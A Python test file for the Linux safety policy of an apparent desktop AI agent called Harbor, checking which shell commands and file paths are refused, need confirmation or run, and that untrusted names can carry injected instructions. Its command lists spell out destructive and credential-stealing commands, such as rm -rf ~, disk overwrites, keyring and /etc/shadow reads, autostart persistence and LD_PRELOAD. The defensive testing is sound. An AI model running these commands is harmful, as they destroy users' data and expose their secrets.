"""The safety policy on a Linux computer: places, commands, the rules file, and letter case.

Every test sets the platform itself, so it means the same on a Mac and on Linux CI. Nothing
here reads the real home folder: HOME and Harbor's folder are in tmp_path.
"""
from __future__ import annotations

import asyncio
import os
import sys
import time
import types

import pytest
import yaml

from service import hostplatform
from service.safety import grants, policy
from service.safety.policy import Tier

MODES = {"view-only": (True, False), "normal": (False, False), "full": (False, True)}


def fake_sandbox(monkeypatch, answer):
    """service.linux.sandbox with `answer`: a value, an exception to raise, or None for no module."""
    name = "service.linux.sandbox"
    import service.linux as package
    if answer is None:
        monkeypatch.setitem(sys.modules, name, None)
        monkeypatch.delattr(package, "sandbox", raising=False)
        return
    module = types.ModuleType(name)

    def full_access_allowed():
        if isinstance(answer, Exception):
            raise answer
        return answer
    module.full_access_allowed = full_access_allowed
    monkeypatch.setitem(sys.modules, name, module)
    monkeypatch.setattr(package, "sandbox", module, raising=False)


@pytest.fixture
def linux(monkeypatch, tmp_path):
    home = tmp_path / "home"
    for name in ("Documents", "Downloads", "work", "project/build", ".moe", ".ssh", ".config"):
        (home / name).mkdir(parents=True)
    (home / "notes.txt").write_text("invented")
    for var in ("XDG_CONFIG_HOME", "XDG_DATA_HOME", "XDG_STATE_HOME", "XDG_CACHE_HOME", "XDG_RUNTIME_DIR"):
        monkeypatch.delenv(var, raising=False)
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("HARBOR_HOME", str(home / ".moe"))
    monkeypatch.setenv("PATH", "/usr/bin:/bin")
    monkeypatch.chdir(home)
    monkeypatch.setattr(hostplatform, "IS_LINUX", True)
    monkeypatch.setattr(hostplatform, "IS_MACOS", False)
    monkeypatch.setattr(hostplatform, "mac_only_reason", lambda tool: "")
    monkeypatch.setattr("service.paths.MOE_DIR", home / ".moe")
    monkeypatch.setattr(policy, "MOE_DIR", home / ".moe")
    monkeypatch.setattr(policy, "MODE_PATH", home / ".moe" / "access_mode.json")
    monkeypatch.setattr(policy, "_CFG", policy._load_linux_snapshot()[0])
    monkeypatch.setattr(policy, "_KEEP_FLOOR", True)
    monkeypatch.setattr(grants, "_CACHE", {})
    monkeypatch.setattr(grants, "GRANTS_PATH", home / ".moe" / "grants.json", raising=False)
    fake_sandbox(monkeypatch, True)
    mode(monkeypatch, "normal")
    return home


def mode(monkeypatch, name):
    read_only, full = MODES[name]
    monkeypatch.setattr(policy, "_READ_ONLY", read_only)
    monkeypatch.setattr(policy, "_FULL_ACCESS", full)


def shell(cmd):
    return policy.decide("shell", {"cmd": cmd}, tool="run_shell")


# --- every guarded folder, under every mode ------------------------------------------------

# Spelled out, so that one dropped from the policy's own lists fails here.
MUST_GUARD = """.ssh .aws .gnupg .netrc .npmrc .pypirc .git-credentials .docker .kube .config/gh .config/gcloud
.local/share/keyrings .local/share/kwalletd .password-store .mozilla .thunderbird .config/google-chrome
.config/chromium .config/BraveSoftware .config/microsoft-edge .config/Signal .config/Bitwarden .config/1Password
.config/rclone .config/goa-1.0 .config/evolution .local/share/evolution .var/app snap .Xauthority .pki .pgpass
.bash_history .zsh_history .python_history .cargo/credentials.toml .claude .codex
.config/autostart .config/autostart-scripts .config/systemd/user .local/share/systemd/user .config/environment.d
.local/share/applications .local/share/dbus-1/services .config/plasma-workspace/env
.config/plasma-workspace/shutdown .local/share/gnome-shell/extensions .local/share/plasma .xprofile .xinitrc
.xsession .xsessionrc .pam_environment .config/sway .config/i3 .config/hypr .config/niri .config/labwc
.config/river .config/wayfire.ini .config/cosmic .config/openbox .config/awesome .config/bspwm .config/sxhkd
.config/qtile .config/waybar .config/kglobalshortcutsrc .config/kwinrc .config/mimeapps.list .config/dconf
.config/xfce4 .local/share/kwin .local/share/kio .local/share/nautilus .local/share/nautilus-python
.local/share/nemo .local/share/caja .local/share/cinnamon .config/containers/systemd .local/share/flatpak
.bashrc .bash_profile .bash_login .bash_logout .bash_aliases .profile .zshrc .zshenv .zprofile .zlogin .inputrc
.config/fish .config/git .gitconfig .vimrc .config/nvim .emacs .emacs.d .tmux.conf .config/tmux .config/kitty
.config/alacritty .config/foot .config/direnv bin .local/bin .cargo/bin go/bin .moe .moe/grants.json
.moe/access_mode.json .config/harbor .local/share/harbor .local/state/harbor .cache/harbor""".split()
HOME_PLACES = sorted({*MUST_GUARD,
    *policy._LINUX_KEYRINGS, *policy._LINUX_SECRET_PLACES, *policy._LINUX_RUN_PLACES,
    *policy._LINUX_SESSION_STARTUP})
SYSTEM_PLACES = (
    "/bin", "/sbin", "/usr", "/usr/bin", "/usr/lib", "/usr/share", "/etc", "/boot", "/efi", "/proc", "/sys",
    "/dev", "/srv", "/opt", "/snap", "/root", "/nix", "/ostree", "/sysroot", "/lib", "/lib64", "/run",
    "/run/user/1000", "/run/systemd", "/var/lib", "/var/cache", "/var/log", "/var/spool", "/var/db", "/var/mail")


@pytest.mark.parametrize("mode_name", MODES)
@pytest.mark.parametrize("place", HOME_PLACES)
def test_no_home_place_is_written_or_deleted_without_a_card(linux, monkeypatch, mode_name, place):
    mode(monkeypatch, mode_name)
    for path in (f"~/{place}", str(linux / place), f"~/{place}/new-file", f"~/./{place.upper()}"):
        for category, tool in (("fs_write", "write_file"), ("fs_delete", "delete_path")):
            assert policy.decide(category, {"path": path}, tool=tool).tier is not Tier.ALLOW, (tool, path)


@pytest.mark.parametrize("mode_name", MODES)
@pytest.mark.parametrize("place", SYSTEM_PLACES)
def test_no_system_place_is_written_or_deleted(linux, monkeypatch, mode_name, place):
    mode(monkeypatch, mode_name)
    for path in (f"{place}/x", f"/{place}/x", f"/proc/self/root{place}/x", f"/tmp/..{place}/x", f"/.{place}/x"):
        for category, tool in (("fs_write", "write_file"), ("fs_delete", "delete_path")):
            assert policy.decide(category, {"path": path}, tool=tool).tier is Tier.DENY, (tool, path)


@pytest.mark.parametrize("place", SYSTEM_PLACES)
def test_the_shell_and_the_file_tools_name_the_same_system_folders(linux, place):
    assert policy._linux_system_write(f"{place}/x"), place
    assert shell(f"echo x > {place}/x").tier is Tier.DENY


@pytest.mark.parametrize("path", ["/usr/local/share/x", "/run/media/sam/usb/photo.jpg", "/mnt/disk/a.txt",
                                  "/var/tmp/a", "/tmp/a"])
def test_places_a_person_may_write_still_ask(linux, path):
    assert policy.decide("fs_write", {"path": path}, tool="write_file").tier is Tier.CONFIRM


@pytest.mark.parametrize("var,default,name", [
    ("XDG_CONFIG_HOME", ".config", "autostart/x.desktop"), ("XDG_CONFIG_HOME", ".config", "harbor/settings"),
    ("XDG_DATA_HOME", ".local/share", "keyrings/login.keyring"), ("XDG_DATA_HOME", ".local/share", "harbor/x"),
    ("XDG_STATE_HOME", ".local/state", "harbor/log"), ("XDG_CACHE_HOME", ".cache", "harbor/x")])
def test_a_moved_xdg_folder_is_guarded_in_both_places(linux, monkeypatch, var, default, name):
    mode(monkeypatch, "full")
    monkeypatch.setenv(var, str(linux / "moved"))
    for path in (f"~/moved/{name}", f"~/{default}/{name}"):
        assert policy.decide("fs_write", {"path": path}, tool="write_file").tier is not Tier.ALLOW, path
    assert shell(f"echo x > ~/moved/{name}").tier is not Tier.ALLOW


def test_the_runtime_folder_is_guarded(linux, monkeypatch):
    mode(monkeypatch, "full")
    monkeypatch.setenv("XDG_RUNTIME_DIR", str(linux / "rt"))
    for path in ("~/rt/harbor/token", f"/run/user/{os.getuid()}/bus"):
        assert policy.decide("fs_read", {"path": path}, tool="read_file").tier is not Tier.ALLOW, path
    assert shell("cat ~/rt/harbor/token | wc -c").tier is not Tier.ALLOW


@pytest.mark.parametrize("folder", [".config", ".local", ".local/share"])
def test_a_folder_holding_guarded_ones_is_not_moved_or_deleted_unasked(linux, monkeypatch, folder):
    mode(monkeypatch, "full")
    assert policy.decide("fs_delete", {"path": f"~/{folder}"}, tool="delete_path").tier is not Tier.ALLOW
    assert policy.decide("fs_write", {"source": f"~/{folder}", "destination": "~/old"},
                         tool="move_path").tier is not Tier.ALLOW


# --- Harbor's data folder in a visible place (HARBOR_HOME) ------------------------------------

@pytest.fixture
def visible_data(linux, monkeypatch):
    data = linux / "harbor-data"
    data.mkdir()
    (data / "notes.txt").write_text("invented")
    (linux / "link").symlink_to(data)
    (linux / "file-link.txt").symlink_to(data / "notes.txt")
    monkeypatch.setenv("HARBOR_HOME", str(data))
    monkeypatch.setattr("service.paths.MOE_DIR", data)
    monkeypatch.setattr(policy, "MOE_DIR", data)
    return data


def spellings(data):
    return ("~/harbor-data/notes.txt", str(data / "notes.txt"), "harbor-data/notes.txt", "./harbor-data/notes.txt",
            "~/HARBOR-data/notes.txt", "~/.//harbor-data//notes.txt", "~/Documents/../harbor-data/notes.txt",
            f"/proc/self/root{data}/notes.txt", "~/link/notes.txt", "link/notes.txt", "~/file-link.txt",
            "~/harbor-data")


def test_a_visible_harbor_folder_is_not_read_without_a_card(linux, visible_data, monkeypatch):
    for path in spellings(visible_data):
        assert policy.private_read_path_hit({"path": path}), path
        assert policy.decide("fs_read", {"path": path}, tool="read_file").tier is Tier.CONFIRM, path
        assert policy.read_only_shell_argv(f"cat {path}") is None, path
    mode(monkeypatch, "view-only")
    assert policy.decide("fs_read", {"path": "~/link/notes.txt"}, tool="read_file").tier is Tier.DENY


@pytest.mark.parametrize("cmd", [
    "cat ~/harbor-data/notes.txt", "grep -r x ~/harbor-data", "grep x $HOME/harbor-data/notes.txt",
    'grep x "$HOME"/harbor-data/notes.txt', "grep x ${HOME}/harbor-data/notes.txt", "cd ~ && cat harbor-data/notes.txt",
    "cd harbor-data && cat notes.txt", "grep x ~/harbor-d*/notes.txt", "grep x link/notes.txt",
    "grep x ~/link/notes.txt", "cat file-link.txt | wc -l", "mv ~/harbor-data ~/old",
    "python3 -c 'print(open(\"harbor-data/notes.txt\").read())'"])
def test_a_command_naming_a_visible_harbor_folder_asks_even_in_full_access(linux, visible_data, monkeypatch, cmd):
    mode(monkeypatch, "full")
    assert shell(cmd).tier is not Tier.ALLOW


def test_a_folder_with_a_longer_name_is_not_harbors(linux, visible_data):
    (linux / "harbor-data-2").mkdir()
    (linux / "harbor-data-2" / "a.txt").write_text("x")
    assert policy.decide("fs_read", {"path": "~/harbor-data-2/a.txt"}, tool="read_file").tier is Tier.ALLOW
    assert shell("cat harbor-data-2/a.txt").tier is Tier.ALLOW


def test_a_link_into_the_keys_asks_in_the_shell(linux, monkeypatch):
    mode(monkeypatch, "full")
    (linux / ".ssh" / "id").write_text("invented")
    (linux / "k").symlink_to(linux / ".ssh")
    assert shell("grep x k/id").tier is Tier.CONFIRM
    assert shell("grep x notes.txt").tier is Tier.ALLOW


# --- commands --------------------------------------------------------------------------------

REFUSED = """rm -rf ~
rm --no-preserve-root -rf /
rm -r --no-pres project
rm -rf /proc/self/root/home
rm -rf /proc/self/cwd
busybox rm -rf ~
busybox rm -rf /etc
env rm -rf ~
env -i A=b rm -rf ~/Documents
env -S 'rm -rf ~'
nice -n 5 rm -rf ~
ionice -c 3 rm -rf ~
setsid rm -rf ~
nohup rm -rf ~ &
timeout 5 rm -rf ~
timeout -s KILL 5 rm -rf ~
stdbuf -oL rm -rf ~
flock /tmp/l rm -rf ~
setsid nice nohup rm -rf ~
echo ~ | xargs rm -rf
systemd-run --user rm -rf ~
flatpak-spawn --host rm -rf ~
/lib64/ld-linux-x86-64.so.2 /bin/rm -rf ~
echo 'rm -rf ~' | at now
gio trash ~/Documents
gio trash file:///home
trash-put ~
awk 'BEGIN{system("rm -rf ~")}'
git -c alias.x='!rm -rf ~' x
tar cf a --checkpoint=1 --checkpoint-action=exec='rm -rf ~' notes.txt
find ~ -delete
find / -name x -delete
find . -fprintf /etc/x a
sed -i s/a/b/ /etc/hosts
cp -t /etc notes.txt
cp --target-directory=/etc notes.txt
cp --target-dir /etc notes.txt
mv -t /tmp ~/Documents
install -t /usr/bin notes.txt
sort -o /etc/hosts notes.txt
sort --output=/etc/hosts notes.txt
curl -o /etc/hosts http://a.example
curl -sSo/etc/hosts http://a.example
curl --output /etc/hosts http://a.example
wget -P /etc http://a.example
wget --directory-prefix=/etc http://a.example
tar -xf a.tar -C /etc
tar xf a.tar --directory=/etc
echo x | tee /etc/hosts
echo x >> /etc/hosts
echo x > /proc/self/root/etc/hosts
cat a > /dev/mmcblk0
cat a > /dev/vda
dd if=a of=/dev/nvme0n1
cp a /dev/sda
wipefs -a /dev/vdb
mkfs.ext4 x
apt install foo
apt-get -y remove foo
dnf install foo
pacman -S foo
pacman -Rns foo
zypper in foo
snap install foo
flatpak uninstall foo
dpkg -i a.deb
rpm -i a.rpm
sudo ls
pkexec rm x
run0 rm x
systemctl suspend
systemctl poweroff
loginctl suspend
kill -9 -1
pkill gnome-shell
passwd
modprobe x""".splitlines()

ASKED = """cat ~/.local/share/*/secrets*
cat ~/.local/share/*/s*
cat ~/.local/share/*/*
cat .local/share/*/sec*
cat ~/.local/share/**/secrets.v1
cat ~/.local/*/*/secrets.v1
cat $HOME/.local/share/[gh]*/sec?ets.v1
cat ~/.local/share/{a,h*}/secrets.*
cat ~/.local/share/*/login.keyring
cp ~/.local/share/*/* /tmp
cd ~/.local/share; cat */secrets*
cd ~/.local && cd share && cat */secrets*
tar -C ~/.local/share -cf /tmp/a */sec*
grep -r x ~/.local/share
secret-tool lookup application harbor
env secret-tool search --all application harbor
keyring get harbor x
keyring -b some.backend get harbor x
python3 -c 'import secretstorage'
gnome-keyring-daemon --replace
cat /proc/self/root/etc/shadow
cat /proc/123/environ
ls /proc/1/cwd/
cat /dev/fd/5
systemd-run --user touch a
echo 'touch a' | at now + 1 minute
crontab -
crontab -r
flatpak-spawn --host ls
gio remove ~/notes.txt
gio trash --empty
dbus-send --session --dest=org.x /a a.b
busctl --user call a b c d
gdbus call --session
secret-tool lookup a b
nsenter -t 1 -m ls
unshare -r ls
echo x > ~/.config/autostart/a.desktop
echo x | tee -a ~/.bashrc
find project -delete
sort -o ~/.bashrc notes.txt
curl -o ~/.bashrc http://a.example
wget -O ~/.config/autostart/a http://a.example
awk 'BEGIN{system("ls")}'
git -c core.pager=ls log
tar cf a --checkpoint=1 --checkpoint-action=exec=sh notes.txt
rsync -e 'sh x' a b
less +!ls notes.txt
date -s 2020-01-01
hostnamectl set-hostname a
timedatectl set-time x
sysctl -w a=b
iptables -F
kill -9 1
loginctl lock-session
gsettings set a b c
nc -U /run/user/1000/harbor/s
LD_PRELOAD=./a.so ls""".splitlines()


@pytest.mark.parametrize("mode_name", MODES)
@pytest.mark.parametrize("cmd", REFUSED)
def test_refused_in_every_mode(linux, monkeypatch, mode_name, cmd):
    mode(monkeypatch, mode_name)
    assert shell(cmd).tier is Tier.DENY


@pytest.mark.parametrize("cmd", ASKED)
def test_never_runs_unasked_and_never_gets_a_standing_yes(linux, monkeypatch, cmd):
    mode(monkeypatch, "full")
    assert shell(cmd).tier is not Tier.ALLOW
    mode(monkeypatch, "view-only")
    assert shell(cmd).tier is Tier.DENY
    assert not grants.is_grantable("run_shell", {"cmd": cmd})


# GNU programs do more than the Mac's: none of these may pass as a command that only reads.
@pytest.mark.parametrize("cmd", [
    "sort -o a notes.txt", "date -s x", "find . -fprintf a b", "awk 1 notes.txt", "git log", "git -c a=b log",
    "tar tf a.tar", "less notes.txt", "man ls", "env", "xargs ls", "tail -f notes.txt", "cat /etc/shadow",
    "cat /proc/self/environ", "ls ..", "cat ~/.ssh/id", "ls --color=always notes.txt", "head --bytes=1 notes.txt",
    "wc --files0-from=notes.txt", "cat snap/firefox/x", "cat notes.txt > a", "./cat notes.txt", "/tmp/cat notes.txt"])
def test_not_a_validated_read(linux, cmd):
    assert policy.read_only_shell_argv(cmd) is None
    assert shell(cmd).tier is Tier.CONFIRM


@pytest.mark.parametrize("cmd", ["ls", "ls -la", "cat notes.txt", "head -n 5 notes.txt", "wc -l notes.txt", "pwd"])
def test_plain_reads_run(linux, cmd):
    assert shell(cmd).tier is Tier.ALLOW


@pytest.mark.parametrize("cmd", ["git status", "make test", "sed -i s/a/b/ notes.txt", "curl -o page http://a.example",
                                 "tar -C /etc -cf backup.tar hosts", "gio trash notes.txt", "apt list --installed",
                                 "cp -t work notes.txt", "timeout 5 make"])
def test_ordinary_work_is_not_stopped_in_full_access(linux, monkeypatch, cmd):
    mode(monkeypatch, "full")
    assert shell(cmd).tier is Tier.ALLOW


@pytest.mark.parametrize("word", ["cat ", "python ", "git -c ", "awk ", "sed ", "apt ", "env ", "cp ", "a=b ",
                                  "/proc/1/", "~/", "{a,", "'", "$(", "curl "])
def test_long_hostile_text_is_judged_in_bounded_time(linux, word):
    """Cost must not multiply with the number of words: 4,000 characters took over 10 s when
    each word looked every guarded folder up again."""
    started = time.process_time()
    shell((word * 4_000)[:4_000])
    shell("env " + " " * 4_000 + "x")
    assert time.process_time() - started < 5


# --- the rules file ------------------------------------------------------------------------------

def test_the_rules_file_is_whole_and_opens_in_the_asking_mode():
    raw = yaml.safe_load(policy.POLICY_LINUX_YAML.read_text())
    assert "shell_allow" not in raw
    assert raw["read_only"] is False and raw["full_access"] is False and raw["disable_safety_floor"] is False
    assert policy._SHELL_BROAD_RM in raw["shell_deny"]          # plain delete lifts exactly this entry
    import re
    for key in policy._LINUX_POLICY_LISTS:
        assert all(re.compile(entry) for entry in raw[key]), key


def test_a_linux_computer_reads_its_own_file_and_a_mac_the_other(monkeypatch):
    monkeypatch.setattr(hostplatform, "IS_LINUX", True)
    assert policy._load_yaml() == yaml.safe_load(policy.POLICY_LINUX_YAML.read_text())
    monkeypatch.setattr(hostplatform, "IS_LINUX", False)
    assert policy._load_yaml() == yaml.safe_load(policy.POLICY_YAML.read_text())


@pytest.mark.parametrize("text", [None, "", "- a", "read_only: false", "{", "\0", "shell_allow"])
def test_missing_or_damaged_rules_stop_the_start(monkeypatch, tmp_path, text):
    damaged = tmp_path / "policy.linux.yaml"
    if text == "shell_allow":
        text = policy.POLICY_LINUX_YAML.read_text() + "\nshell_allow: ['ls']\n"
    if text is not None:
        damaged.write_text(text)
    monkeypatch.setattr(hostplatform, "IS_LINUX", True)
    monkeypatch.setattr(policy, "POLICY_LINUX_YAML", damaged)
    with pytest.raises(RuntimeError, match="safety rules"):
        policy._load_snapshot()


@pytest.mark.parametrize("key", policy._LINUX_POLICY_LISTS)
def test_rules_missing_one_list_stop_the_start(monkeypatch, tmp_path, key):
    raw = yaml.safe_load(policy.POLICY_LINUX_YAML.read_text())
    del raw[key]
    (tmp_path / "p.yaml").write_text(yaml.safe_dump(raw))
    monkeypatch.setattr(hostplatform, "IS_LINUX", True)
    monkeypatch.setattr(policy, "POLICY_LINUX_YAML", tmp_path / "p.yaml")
    with pytest.raises(RuntimeError):
        policy._load_snapshot()


# --- tools this computer does not have ---------------------------------------------------------

@pytest.mark.parametrize("mode_name", MODES)
def test_a_tool_this_computer_lacks_is_refused_by_name(linux, monkeypatch, mode_name):
    mode(monkeypatch, mode_name)
    monkeypatch.setattr(hostplatform, "mac_only_reason", lambda tool: "Not here." if tool == "read_file" else "")
    assert policy.decide("fs_read", {"path": "~/notes.txt"}, tool="read_file") == policy.Decision(Tier.DENY, "Not here.")

    def broken(tool):
        raise OSError("invented")
    monkeypatch.setattr(hostplatform, "mac_only_reason", broken)
    assert policy.decide("fs_read", {"path": "~/notes.txt"}, tool="read_file").tier is Tier.DENY


# --- letter case -------------------------------------------------------------------------------

def test_a_grant_for_one_folder_does_not_cover_another_case(linux):
    (linux / "Work").mkdir(exist_ok=True)
    grants.grant("write_file", {"path": str(linux / "work" / "a.txt")})
    lower = policy.decide("fs_write", {"path": str(linux / "work" / "a.txt")}, tool="write_file")
    upper = policy.decide("fs_write", {"path": str(linux / "Work" / "a.txt")}, tool="write_file")
    assert upper.tier is Tier.CONFIRM
    assert lower.tier is Tier.ALLOW


@pytest.mark.parametrize("path", ["~/.SSH/id", "~/.Config/Autostart/x", "/ETC/hosts", "/usr/LOCAL/x"])
def test_guarded_places_match_in_any_case(linux, monkeypatch, path):
    mode(monkeypatch, "full")
    assert policy.decide("fs_write", {"path": path}, tool="write_file").tier is not Tier.ALLOW


# --- a Mac never reaches any of this --------------------------------------------------------------

def test_a_mac_decides_without_the_linux_rules(monkeypatch, tmp_path):
    """Every Linux function raises here, and every command above is still judged."""
    home = tmp_path / "home"
    (home / ".moe").mkdir(parents=True)
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setattr(hostplatform, "IS_LINUX", False)
    monkeypatch.setattr(hostplatform, "IS_MACOS", True)
    reached = []
    inert = {"_linux_password_folders", "_linux_always_asks", "linux_always_asks", "linux_harbor_dirs", "linux_user_folders"}
    for name, value in list(vars(policy).items()):
        if isinstance(value, types.FunctionType) and "linux" in name and name != "_on_linux" and name not in inert:
            monkeypatch.setattr(policy, name, lambda *a, _n=name, **k: reached.append(_n))
    calls = [("shell", {"cmd": cmd}, "run_shell") for cmd in REFUSED + ASKED]
    calls += [(category, {"path": path}, tool) for path in ("~/.config/autostart/x", "/opt/x", "~/a")
              for category, tool in (("fs_read", "read_file"), ("fs_write", "write_file"), ("fs_delete", "delete_path"))]
    calls += [("system_write", {"action": "sleep"}, "lock_or_sleep"), ("app_control", {"name": "Notes"}, "open_app")]
    for name in MODES:
        mode(monkeypatch, name)
        for category, args, tool in calls:
            policy.decide(category, args, tool=tool)
    assert reached == []
    assert policy.full_access_offer() == (True, "")
    assert policy.linux_harbor_dirs() == policy.linux_user_folders() == []
    assert policy.linux_always_asks("clipboard_read", {}) is None


@pytest.mark.parametrize("cmd", [
    "cat ~/.local/share/notes/*", "cat ~/.local/share/*/a.txt", "cat ~/.local/share/*/*.txt", "ls ~/.local/share/*",
    "cat ~/Documents/*.txt", "grep -rn x ~/project/*/src", "cp ~/Documents/a* ~/work", "git log --grep keyring",
    "cat ~/.local/state/*/a.log"])
def test_a_wildcard_that_can_not_name_a_password_file_is_let_through(linux, monkeypatch, cmd):
    mode(monkeypatch, "full")
    assert shell(cmd).tier is policy.Tier.ALLOW, shell(cmd).reason


def test_a_wildcard_is_worked_out_where_the_data_folder_was_moved_to(linux, monkeypatch):
    mode(monkeypatch, "full")
    monkeypatch.setenv("XDG_DATA_HOME", str(linux / "files" / "shared"))
    for cmd in ("cat ~/files/shared/*/secrets*", "cat ~/files/*/*/secrets*", 'cat "$XDG_DATA_HOME"/*/secrets*',
                "cat ~/.local/share/*/secrets*"):
        assert shell(cmd).tier is policy.Tier.CONFIRM, cmd
    assert shell("cat ~/files/shared/*/a.txt").tier is policy.Tier.ALLOW


@pytest.mark.parametrize("cmd", ["secret-tool lookup application harbor", "cat ~/.local/share/*/secrets*"])
def test_the_two_commands_the_audit_named_never_run_unasked(linux, monkeypatch, cmd):
    """On #130 alone the first was let through in Full access; the rules here came with #135."""
    for name in MODES:
        mode(monkeypatch, name)
        assert shell(cmd).tier in (policy.Tier.CONFIRM, policy.Tier.DENY), name


@pytest.mark.parametrize("path, reaches", [
    ("/h*/*/.local/share/*/secrets*", True), ("/*/*/.local/share/h*/s*", True),
    ("/h*/*/.local/share/*/a.txt", False), ("/h*/*/*/share/harbor/secrets.v1", False)])   # `*` never means `.local`
def test_a_wildcard_for_the_home_folder_itself_is_worked_out(path, reaches):
    assert policy._linux_pattern_names(path, "/home/invented/.local/share", False) is reaches


_SPEECH = [("a", "a"), ("a.txt", "a"), ("a.wav", "a"), ("sub/", "sub/Speech"), ("sub", "sub/Speech"), ("new/", "new/Speech")]


@pytest.mark.parametrize("save_to, name", _SPEECH)
def test_the_card_for_saved_speech_names_the_file_the_tool_writes(linux, monkeypatch, save_to, name):
    """The Linux voice tool takes its name from speech_output_path too."""
    mode(monkeypatch, "normal")
    (linux / "sub").mkdir()
    real = linux / f"{name}.wav"
    args = {"text": "invented", "save_to": f"{linux}/{save_to}"}
    assert policy.speech_output_path(args["save_to"]) == real
    said = policy.decide("app_control", args, "text_to_speech")
    assert said.tier is policy.Tier.CONFIRM and f"{name}.wav" in said.reason and ".aiff" not in said.reason
    real.parent.mkdir(exist_ok=True)
    real.write_bytes(b"x")
    said = policy.decide("app_control", args, "text_to_speech")
    assert said.tier is policy.Tier.DENY and f"refusing to overwrite {real}" in said.reason


def test_a_backslash_is_part_of_a_name_on_linux_and_ends_a_folder_s_on_a_mac(linux, monkeypatch):
    assert policy.speech_output_path("/x/a\\") == policy.Path("/x/a\\.wav")
    monkeypatch.setattr(hostplatform, "IS_LINUX", False)
    assert policy.speech_output_path("/x/a\\") == policy.Path("/x/a\\/Speech.aiff")


@pytest.mark.parametrize("save_to, name", _SPEECH + [(" a.wav ", "a")])
def test_the_mac_s_say_writes_the_file_its_card_names(monkeypatch, tmp_path, save_to, name):
    from service.tools import speech_tools
    monkeypatch.setattr(hostplatform, "IS_LINUX", False)
    monkeypatch.chdir(tmp_path)
    (tmp_path / "sub").mkdir()
    seen = []
    monkeypatch.setattr(speech_tools.subprocess, "run",
                        lambda argv, **kw: seen.append(argv) or types.SimpleNamespace(returncode=0))
    speech_tools.text_to_speech("invented", save_to=save_to)
    written = seen[0][seen[0].index("-o") + 1]
    assert written == f"{name}.aiff" == dict(policy._derived_path_operands(
        "text_to_speech", {"save_to": save_to}))["derived output"]


@pytest.mark.parametrize("name, category", [("media_control", "app_control"), ("system_status", "system_read")])
def test_names_other_people_choose_count_as_outside_text(linux, monkeypatch, name, category):
    """A track's title, a Wi-Fi network's or a Bluetooth device's name can hold instructions."""
    assert policy.turn_reads_untrusted(name, category, {})
    allowed = policy.Decision(policy.Tier.ALLOW, "full-access mode")
    after = policy.after_untrusted_read_decision("add_reminder", "assistant_write", {"title": "invented"}, allowed)
    assert after.tier is policy.Tier.CONFIRM          # what the loop does once such a read is in the turn
    monkeypatch.setattr(hostplatform, "IS_LINUX", False)
    assert policy.turn_reads_untrusted(name, category, {}) is False    # the Mac's choice, kept



@pytest.mark.parametrize("cmd", [
    "cd ~/.config && cp a autostart/b.desktop", "cd ~/.config; mkdir -p systemd/user; cp x systemd/user/y.service",
    "cd ~ && cd .config && cp a autostart/x.desktop", "cd ~/.local/share && cp a applications/x.desktop",
    "cd ~/.local && cat share/keyrings/login.keyring", "git -C ~/.config cp a autostart/b.desktop"])
def test_a_startup_or_password_folder_reached_through_cd_asks_in_full_access(linux, monkeypatch, cmd):
    mode(monkeypatch, "full")
    monkeypatch.setattr(policy, "_linux_link_hit", lambda cmd: None)   # a Mac's /var is a link: judged by name
    assert shell(cmd).tier is policy.Tier.CONFIRM, shell(cmd).reason


@pytest.mark.parametrize("cmd", ["cd ~/Projects && cp a b", "cd ~/.config && ls", "cat /etc/passwd"])
def test_what_cd_reaches_elsewhere_still_runs_in_full_access(linux, monkeypatch, cmd):
    mode(monkeypatch, "full")
    assert shell(cmd).tier is policy.Tier.ALLOW, shell(cmd).reason


@pytest.mark.parametrize("cmd, words", [("passwd", "passwd"), ("ls; passwd", "passwd"),
                                        ("/usr/bin/passwd", "/usr/bin/passwd"), ("sudo passwd root", "sudo")])
def test_passwd_as_a_command_is_refused_in_plain_words(linux, monkeypatch, cmd, words):
    for name in MODES:
        mode(monkeypatch, name)
        said = shell(cmd)
        assert said.tier is policy.Tier.DENY and f"because of “{words}”" in said.reason
        assert not any(mark in said.reason for mark in ("(?", "\\", "[^", "pattern"))


def test_a_protected_place_is_named_in_plain_words(linux, monkeypatch):
    mode(monkeypatch, "full")
    said = policy.decide("fs_write", {"path": "/etc/hosts", "content": "x"}, "write_file")
    assert said.tier is policy.Tier.DENY and said.reason == (
        "Harbor won't change /etc/hosts: it is one of this computer's protected places.")


def test_the_speech_card_names_the_whole_place(linux, monkeypatch):
    mode(monkeypatch, "normal")
    said = policy.decide("app_control", {"text": "invented", "save_to": "a"}, "text_to_speech")
    assert said.reason == f"saving spoken audio to {linux}/a.wav"


@pytest.mark.parametrize("name", ["setup.cmd", "x.com", "y.scr", "z.pif", "old.kdesktop", "a.jar", "b.exe",
                                  "c.msi", "d.AppImage"])
def test_a_file_that_runs_is_not_given_to_the_default_opener(linux, monkeypatch, name):
    (linux / name).write_text("invented")
    assert policy._linux_app_open_hit("", str(linux / name)), name


@pytest.mark.parametrize("start", [b"[Desktop Entry]\nExec=x", b"\n [KDE Desktop Entry]", b"\x7fELF\x02", b"MZ\x90",
                                   b"#!/bin/sh\n", b"[InternetShortcut]\nURL=file:///x"])
def test_a_launcher_or_program_by_another_name_is_not_given_to_the_default_opener(linux, start):
    (linux / "notes.txt").write_bytes(start)
    assert policy._linux_app_open_hit("", str(linux / "notes.txt"))


@pytest.mark.parametrize("start", [b"[desktop entry]\nExec=x", b"[InternetShortCut]\nURL=file:///x",
                                   b"[kde DESKTOP entry]\n", b"; a comment\n[InternetShortcut]\nURL=file:///x",
                                   b"# a comment\n\n  ; another\n[Desktop Entry]\nExec=x",
                                   b"\xef\xbb\xbf;x\r\n[desktop entry]\r\n", b"; only comments\n" * 400])
def test_a_launcher_in_another_case_or_behind_comments_is_not_given_to_the_default_opener(linux, start):
    (linux / "notes.txt").write_bytes(start)
    assert policy._linux_app_open_hit("", str(linux / "notes.txt"))


@pytest.mark.parametrize("text", ["; a comment\nOnly words, then [Desktop Entry].", "# notes\n\nA list:\n[x] done",
                                  "[Desktop Entries of mine]\n"])
def test_a_plain_file_with_comments_is_still_given_to_the_default_opener(linux, text):
    (linux / "notes.txt").write_text(text)
    assert policy._linux_app_open_hit("", str(linux / "notes.txt")) is None


def test_a_plain_file_is_given_to_the_default_opener(linux):
    (linux / "notes.txt").write_text("Only a mention of [Desktop Entry], further in.")
    assert policy._linux_app_open_hit("", str(linux / "notes.txt")) is None


def test_a_request_to_lock_ends_with_its_turn():
    from service.agent import loop
    assert getattr(loop.run_agent, "forgets_lock_request", False)

    async def turn():
        assert policy._LOCK_ASKED.get() is None         # nothing carried in from before the turn
        policy.note_lock_asked("lock")
